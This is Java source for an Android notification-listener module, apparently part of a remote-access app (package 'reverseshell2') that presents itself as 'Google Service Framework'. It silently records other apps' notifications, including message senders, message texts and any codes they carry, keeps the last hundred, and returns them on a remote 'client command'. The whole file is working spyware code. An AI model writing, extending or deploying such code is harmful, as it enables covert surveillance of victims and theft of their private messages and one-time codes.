package com.example.reverseshell2;

import android.app.Notification;
import android.content.ComponentName;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Parcelable;
import android.provider.Settings;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.text.TextUtils;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

/**
 * [v19] Service d'acces aux notifications (NotificationListenerService).
 *
 * L'utilisateur l'active UNE SEULE FOIS dans Parametres > Notifications >
 * Acces aux notifications (ou Applications > Acces speciaux > Acces aux
 * notifications) pour "Google Service Framework" ; Android le maintient actif
 * ensuite, y compris apres redemarrage.
 *
 * Chaque notification utile (hors propres notifications, notifications
 * persistantes et resumes de groupe) est stockee dans un anneau persistant de
 * MAX_ITEMS entrees (SharedPreferences) : paquet, application, titre, texte,
 * sous-titre, horodatage. La commande client getNotifications renvoie les
 * entrees les plus recentes ; clearNotifications vide l'historique.
 */
public class EbolaNotificationService extends NotificationListenerService {
    private static final String TAG = "EbolaNotification";
    private static final String PREFS = "ebola_notifications";
    private static final String KEY_ITEMS = "items";
    public static final int MAX_ITEMS = 100;

    // [FIX] chaines d'extras ajoutees apres l'API 21 : litteraux pour eviter
    // tout NoSuchFieldError sur Android 5.x (minSdk 21).
    private static final String EXTRA_SUMMARY_TEXT = "android.summaryText";
    private static final String EXTRA_MESSAGES = "android.messages";

    private static final Object LOCK = new Object();
    private static volatile boolean connected = false;
    private static volatile EbolaNotificationService instance = null;

    /** Vrai si le listener est lie par le systeme ou active dans les parametres. */
    public static boolean isEnabled(Context context) {
        if (connected || instance != null) {
            return true;
        }
        if (context == null) {
            return false;
        }
        try {
            String enabled = Settings.Secure.getString(context.getContentResolver(),
                    "enabled_notification_listeners");
            if (TextUtils.isEmpty(enabled)) {
                return false;
            }
            ComponentName cn = new ComponentName(context, EbolaNotificationService.class);
            String full = cn.flattenToString();
            String flat = cn.flattenToShortString();
            for (String item : enabled.split(":")) {
                String s = item == null ? "" : item.trim();
                if (s.equalsIgnoreCase(full) || s.equalsIgnoreCase(flat)) {
                    return true;
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "isEnabled: " + t);
        }
        return false;
    }

    @Override
    public void onListenerConnected() {
        super.onListenerConnected();
        connected = true;
        instance = this;
        Log.d(TAG, "listener connecte");
    }

    @Override
    public void onListenerDisconnected() {
        connected = false;
        if (instance == this) {
            instance = null;
        }
        super.onListenerDisconnected();
    }

    @Override
    public void onDestroy() {
        connected = false;
        if (instance == this) {
            instance = null;
        }
        super.onDestroy();
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn == null || sbn.getNotification() == null) {
            return;
        }
        try {
            String pkg = sbn.getPackageName();
            if (pkg == null || pkg.isEmpty() || pkg.equals(getPackageName())) {
                return;
            }
            Notification n = sbn.getNotification();
            int flags = n.flags;
            // Ignorer les notifications persistantes (musique, charge, USB...)
            // et les resumes de groupe (doublons des notifications enfants).
            if ((flags & Notification.FLAG_ONGOING_EVENT) != 0) {
                return;
            }
            if ((flags & Notification.FLAG_GROUP_SUMMARY) != 0) {
                return;
            }
            Bundle extras = n.extras;
            if (extras == null) {
                return;
            }
            String title = clean(str(extras.getCharSequence(Notification.EXTRA_TITLE)));
            String text = clean(str(extras.getCharSequence(Notification.EXTRA_TEXT)));
            String big = clean(str(extras.getCharSequence(Notification.EXTRA_BIG_TEXT)));
            String sub = clean(str(extras.getCharSequence(Notification.EXTRA_SUB_TEXT)));
            if (sub.isEmpty() && Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                sub = clean(str(extras.getCharSequence(EXTRA_SUMMARY_TEXT)));
            }

            String lines = extractLines(extras);
            String effective = !lines.isEmpty() ? lines : (!big.isEmpty() ? big : text);
            if (effective.isEmpty() && title.isEmpty()) {
                return;
            }
            if (title.length() > 300) {
                title = title.substring(0, 300) + "...";
            }
            if (sub.length() > 300) {
                sub = sub.substring(0, 300) + "...";
            }
            long time = sbn.getPostTime() > 0L ? sbn.getPostTime() : System.currentTimeMillis();
            store(pkg, title, effective, sub, time);
        } catch (Throwable t) {
            Log.w(TAG, "onNotificationPosted: " + t);
        }
    }

    private static String extractLines(Bundle extras) {
        StringBuilder lines = new StringBuilder();
        try {
            CharSequence[] arr = extras.getCharSequenceArray(Notification.EXTRA_TEXT_LINES);
            if (arr != null) {
                for (CharSequence cs : arr) {
                    String s = clean(str(cs));
                    if (s.isEmpty()) {
                        continue;
                    }
                    if (lines.length() > 0) {
                        lines.append(" / ");
                    }
                    lines.append(s);
                }
            }
        } catch (Throwable ignored) {
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N && lines.length() == 0) {
            try {
                // MessagingStyle : Bundle[] (API 24-27) ou Message[] (API 28+).
                Parcelable[] msgs = extras.getParcelableArray(EXTRA_MESSAGES);
                if (msgs != null) {
                    for (Parcelable p : msgs) {
                        if (p == null) {
                            continue;
                        }
                        String sender = "";
                        String mtext = "";
                        if (p instanceof Bundle) {
                            Bundle mb = (Bundle) p;
                            sender = clean(str(mb.getCharSequence("sender")));
                            mtext = clean(str(mb.getCharSequence("text")));
                        } else {
                            try {
                                Object sPerson = p.getClass().getMethod("getSenderPerson").invoke(p);
                                if (sPerson != null) {
                                    Object nm = sPerson.getClass().getMethod("getName").invoke(sPerson);
                                    sender = clean(str((CharSequence) nm));
                                }
                            } catch (Throwable ignored) {
                            }
                            try {
                                Object t = p.getClass().getMethod("getText").invoke(p);
                                if (t instanceof CharSequence) {
                                    mtext = clean(t.toString());
                                }
                            } catch (Throwable ignored) {
                            }
                        }
                        if (mtext.isEmpty()) {
                            continue;
                        }
                        if (lines.length() > 0) {
                            lines.append(" / ");
                        }
                        if (!sender.isEmpty()) {
                            lines.append(sender).append(": ");
                        }
                        lines.append(mtext);
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return clean(lines.toString());
    }

    private void store(String pkg, String title, String text, String sub, long time) {
        synchronized (LOCK) {
            try {
                SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
                JSONArray arr = new JSONArray(prefs.getString(KEY_ITEMS, "[]"));
                // Dedupe des reposts identiques recents (reconnexion du listener,
                // mise a jour sans nouveau contenu).
                int start = Math.max(0, arr.length() - 5);
                for (int i = arr.length() - 1; i >= start; i--) {
                    JSONObject old = arr.optJSONObject(i);
                    if (old != null && pkg.equals(old.optString("pkg"))
                            && title.equals(old.optString("title"))
                            && text.equals(old.optString("text"))) {
                        return;
                    }
                }
                JSONObject item = new JSONObject();
                item.put("pkg", pkg);
                item.put("app", appLabel(this, pkg));
                item.put("title", title);
                item.put("text", text);
                item.put("sub", sub);
                item.put("time", time);
                arr.put(item);
                while (arr.length() > MAX_ITEMS) {
                    arr.remove(0);
                }
                prefs.edit().putString(KEY_ITEMS, arr.toString()).apply();
            } catch (Throwable t) {
                Log.w(TAG, "store: " + t);
            }
        }
    }

    /** Texte formate des notifications les plus recentes (plus recente en premier). */
    public static String getRecentText(Context context, int limit) {
        if (context == null) {
            return "Contexte indisponible.";
        }
        JSONArray arr;
        synchronized (LOCK) {
            try {
                SharedPreferences prefs = context.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
                arr = new JSONArray(prefs.getString(KEY_ITEMS, "[]"));
            } catch (Throwable t) {
                return "Erreur lecture notifications : " + t.getMessage();
            }
        }
        int total = arr.length();
        if (total == 0) {
            return "Aucune notification recente enregistree.\n"
                    + "Les notifications ne sont collectees que si l'acces aux notifications "
                    + "est active sur le client.";
        }
        int n = Math.min(Math.max(limit, 1), total);
        SimpleDateFormat fmt = new SimpleDateFormat("dd/MM HH:mm", Locale.getDefault());
        StringBuilder sb = new StringBuilder();
        sb.append("Notifications recentes (").append(n).append("/").append(total).append(") :\n\n");
        int shown = 0;
        for (int i = total - 1; i >= 0 && shown < n; i--) {
            JSONObject item = arr.optJSONObject(i);
            if (item == null) {
                continue;
            }
            shown++;
            String app = item.optString("app", item.optString("pkg", "?"));
            String title = item.optString("title", "");
            String text = item.optString("text", "");
            String sub = item.optString("sub", "");
            long ts = item.optLong("time", 0L);
            StringBuilder entry = new StringBuilder();
            entry.append(shown).append(". ");
            if (ts > 0L) {
                entry.append("[").append(fmt.format(new Date(ts))).append("] ");
            }
            entry.append(app);
            if (!title.isEmpty()) {
                entry.append(" - ").append(title);
            }
            if (!sub.isEmpty()) {
                entry.append(" (").append(sub).append(")");
            }
            entry.append("\n");
            if (!text.isEmpty()) {
                entry.append("   ").append(text).append("\n");
            }
            if (sb.length() + entry.length() > 12000) {
                sb.append("... (liste tronquee, demandez moins de notifications)\n");
                break;
            }
            sb.append(entry);
        }
        return sb.toString().trim();
    }

    public static void clear(Context context) {
        if (context == null) {
            return;
        }
        synchronized (LOCK) {
            try {
                context.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit()
                        .remove(KEY_ITEMS).apply();
            } catch (Throwable ignored) {
            }
        }
    }

    private static String appLabel(Context context, String pkg) {
        try {
            PackageManager pm = context.getPackageManager();
            ApplicationInfo ai = pm.getApplicationInfo(pkg, 0);
            CharSequence label = pm.getApplicationLabel(ai);
            if (label != null && label.length() > 0) {
                return label.toString();
            }
        } catch (Throwable ignored) {
        }
        return pkg;
    }

    private static String str(CharSequence cs) {
        return cs == null ? "" : cs.toString();
    }

    private static String clean(String s) {
        if (s == null) {
            return "";
        }
        String out = s.replace('\r', ' ').replace('\n', ' ').trim();
        if (out.length() > 600) {
            out = out.substring(0, 600) + "...";
        }
        return out;
    }
}
